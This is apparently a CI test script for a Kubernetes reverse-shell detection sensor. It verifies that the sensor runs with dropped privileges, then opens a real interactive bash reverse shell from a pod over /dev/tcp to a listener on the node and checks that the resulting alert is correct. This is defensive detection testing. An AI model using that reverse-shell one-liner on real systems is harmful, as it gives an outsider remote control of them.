#!/bin/bash
# @file check.sh
# @brief Starts a Kubernetes of one node on this machine, runs the sensor in it as the manifests say, opens a
#        shell from a pod and checks what the sensor says about it and what the sensor may do.
# @author Santiago Caicedo
#
# Usage: check.sh K3S IMAGE.tar. K3S is the program of k3s, and IMAGE.tar the image that the DaemonSet names.
# It loads the sensor into the running kernel and leaves a cluster behind. It is meant for a machine that is
# thrown away afterwards, as a CI runner is.
set -euo pipefail

if [ "${CI:-}" != true ]; then
  echo "check.sh changes the machine it runs on; it runs only in CI" >&2
  exit 1
fi

k3s=$(readlink -f "$1")
image=$(readlink -f "$2")
manifests=$(cd "$(dirname "$0")/../../packaging/kubernetes" && pwd)
unit=shellwatch-check-k3s
# The user that the DaemonSet tells the sensor to become.
user=62871
# The pod that is attacked, with an image that has a bash and nothing to listen with.
namespace=shop
pod=web
container=app
victim=debian:trixie-slim@sha256:faa19aad47c2bab02ff384beff2e98af8a452d6a089015a639b502e123d48979
port=4444

# kubectl is the one inside k3s, with the configuration that k3s writes for root.
kubectl() {
  "${k3s}" kubectl "$@"
}

# fail prints a message and what the cluster and the sensor said, and ends the test.
fail() {
  echo "FAIL: $*" >&2
  {
    kubectl get nodes,pods --all-namespaces -o wide
    kubectl -n shellwatch describe daemonset,pods
    kubectl -n shellwatch logs daemonset/shellwatch --tail=50
    kubectl -n "${namespace}" describe pods
    journalctl --no-pager -u "${unit}" -n 60
  } >&2 || true
  exit 1
}

# sensor_pid prints the pid of the sensor, as the node sees it.
sensor_pid() {
  pgrep -x shellwatch | head -1 || true
}

# field prints the values of a line of a status file of /proc, with one space between them.
field() {
  awk -v name="$1:" '$1 == name { $1 = ""; sub(/^ /, ""); print }' "$2"
}

echo "== the cluster"
# As the unit of k3s does it, and with nothing that the test does not use.
systemd-run --quiet --unit="${unit}" --collect -p Delegate=yes -p KillMode=process \
  -p LimitNOFILE=1048576 -p LimitNPROC=infinity -p TasksMax=infinity \
  "${k3s}" server --write-kubeconfig-mode=600 \
  --disable=traefik --disable=servicelb --disable=metrics-server --disable=local-storage
for _ in $(seq 120); do
  [ -n "$(kubectl get nodes -o name 2> /dev/null)" ] && break
  sleep 1
done
kubectl wait --for=condition=Ready node --all --timeout=180s > /dev/null || fail "the node is not ready"
node=$(kubectl get nodes -o jsonpath='{.items[0].metadata.name}')
address=$(kubectl get nodes -o jsonpath='{.items[0].status.addresses[?(@.type=="InternalIP")].address}')
[ -n "${address}" ] || fail "the node has no address"
kubectl get nodes -o wide

echo "== the sensor"
"${k3s}" ctr images import "${image}" > /dev/null || fail "the image cannot be given to the node"
kubectl apply -f "${manifests}" || fail "the manifests are refused"
kubectl -n shellwatch rollout status daemonset/shellwatch --timeout=180s || fail "the sensor does not start"
# It is watching once it has become the other user: that is the last thing it does before.
pid=""
for _ in $(seq 60); do
  pid=$(sensor_pid)
  [ -n "${pid}" ] && [ "$(field Uid "/proc/${pid}/status")" = "${user} ${user} ${user} ${user}" ] && break
  sleep 0.5
done
[ -n "${pid}" ] || fail "there is no process of the sensor on the node"

echo "== what the sensor may do"
for status in /proc/"${pid}"/task/*/status; do
  [ "$(field Uid "${status}")" = "${user} ${user} ${user} ${user}" ] || fail "a thread is not user ${user}: $(field Uid "${status}")"
  [ "$(field Gid "${status}")" = "${user} ${user} ${user} ${user}" ] || fail "a thread is not group ${user}: $(field Gid "${status}")"
  [ -z "$(field Groups "${status}")" ] || fail "a thread is in more groups: $(field Groups "${status}")"
  for set in CapInh CapPrm CapEff CapAmb; do
    [ "$(field "${set}" "${status}")" = 0000000000000000 ] || fail "a thread kept capabilities: ${set} $(field "${set}" "${status}")"
  done
  [ "$(field NoNewPrivs "${status}")" = 1 ] || fail "a thread can get new privileges"
  [ "$(field Seccomp "${status}")" = 2 ] || fail "a thread has no filter of system calls"
done
[ "$(readlink "/proc/${pid}/ns/pid")" = "$(readlink /proc/1/ns/pid)" ] || fail "it does not see the processes of the node"
[ "$(readlink "/proc/${pid}/ns/net")" != "$(readlink /proc/1/ns/net)" ] || fail "it is on the network of the node"
grep -q serviceaccount "/proc/${pid}/mountinfo" && fail "it was given a token for the API server"
awk '$5 == "/" && $6 ~ /^ro(,|$)/ { found = 1 } END { exit !found }' "/proc/${pid}/mountinfo" ||
  fail "it can write to its file system"
privileged=$(kubectl -n shellwatch get pods -o jsonpath='{.items[*].spec.containers[*].securityContext.privileged}')
[ "${privileged}" = false ] || fail "the container is privileged: ${privileged}"
echo "user ${user}, no capabilities in $(find "/proc/${pid}/task" -mindepth 1 -maxdepth 1 | wc -l) threads"

echo "== a pod to attack"
kubectl create namespace "${namespace}"
for _ in $(seq 60); do
  kubectl -n "${namespace}" get serviceaccount default > /dev/null 2>&1 && break
  sleep 0.5
done
kubectl apply -f - << YAML || fail "the pod is refused"
apiVersion: v1
kind: Pod
metadata:
  name: ${pod}
  namespace: ${namespace}
spec:
  restartPolicy: Never
  terminationGracePeriodSeconds: 1
  containers:
    - name: ${container}
      image: ${victim}
      command: ["sleep", "infinity"]
YAML
kubectl -n "${namespace}" wait --for=condition=Ready "pod/${pod}" --timeout=180s || fail "the pod does not start"
uid=$(kubectl -n "${namespace}" get pod "${pod}" -o jsonpath='{.metadata.uid}')
id=$(kubectl -n "${namespace}" get pod "${pod}" -o jsonpath='{.status.containerStatuses[0].containerID}')
id=${id##*://}
# The kubelet makes the link that names the container after it has started it.
sleep 2

echo "== an alert"
python3 - "${port}" << 'PY' &
import socket, sys, time
listener = socket.socket()
listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
listener.bind(("0.0.0.0", int(sys.argv[1])))
listener.listen(1)
listener.settimeout(60)
connection, _ = listener.accept()
time.sleep(1)
connection.sendall(b"exit\n")
time.sleep(1)
PY
listener=$!
sleep 1
# A shell of the pod, on a connection to the node.
kubectl -n "${namespace}" exec "${pod}" -c "${container}" -- \
  bash -c "exec bash -i >& /dev/tcp/${address}/${port} 0>&1" || true
wait "${listener}" || fail "the pod did not reach the node"
alert=""
for _ in $(seq 20); do
  alert=$(kubectl -n shellwatch logs daemonset/shellwatch | grep '^{' |
    jq -c --argjson port "${port}" 'select(.rule.id == "R1" and .destination.port == $port)' | head -1) || true
  [ -n "${alert}" ] && break
  sleep 0.5
done
[ -n "${alert}" ] || fail "there is no alert about the shell of the pod"
jq '{rule, host: .host.hostname, process: {pid: .process.pid, executable: .process.executable}, destination, container, orchestrator}' <<< "${alert}"

# says checks one field of the alert.
says() {
  got=$(jq -r "$1" <<< "${alert}")
  [ "${got}" = "$2" ] || fail "the alert has $1 = ${got}, want $2"
}
says .orchestrator.type kubernetes
says .orchestrator.namespace "${namespace}"
says .orchestrator.resource.type pod
says .orchestrator.resource.name "${pod}"
says .orchestrator.resource.id "${uid}"
says .container.name "${container}"
says .container.id "${id}"
says .host.hostname "${node}"

echo "== the end"
[ "$(sensor_pid)" = "${pid}" ] || fail "the sensor is not the process that it was"
restarts=$(kubectl -n shellwatch get pods -o jsonpath='{.items[*].status.containerStatuses[*].restartCount}')
[ "${restarts}" = 0 ] || fail "the sensor was started ${restarts} more time(s)"
kubectl delete namespace "${namespace}" --wait=false > /dev/null
kubectl delete -f "${manifests}" --wait=false > /dev/null
echo "ok"
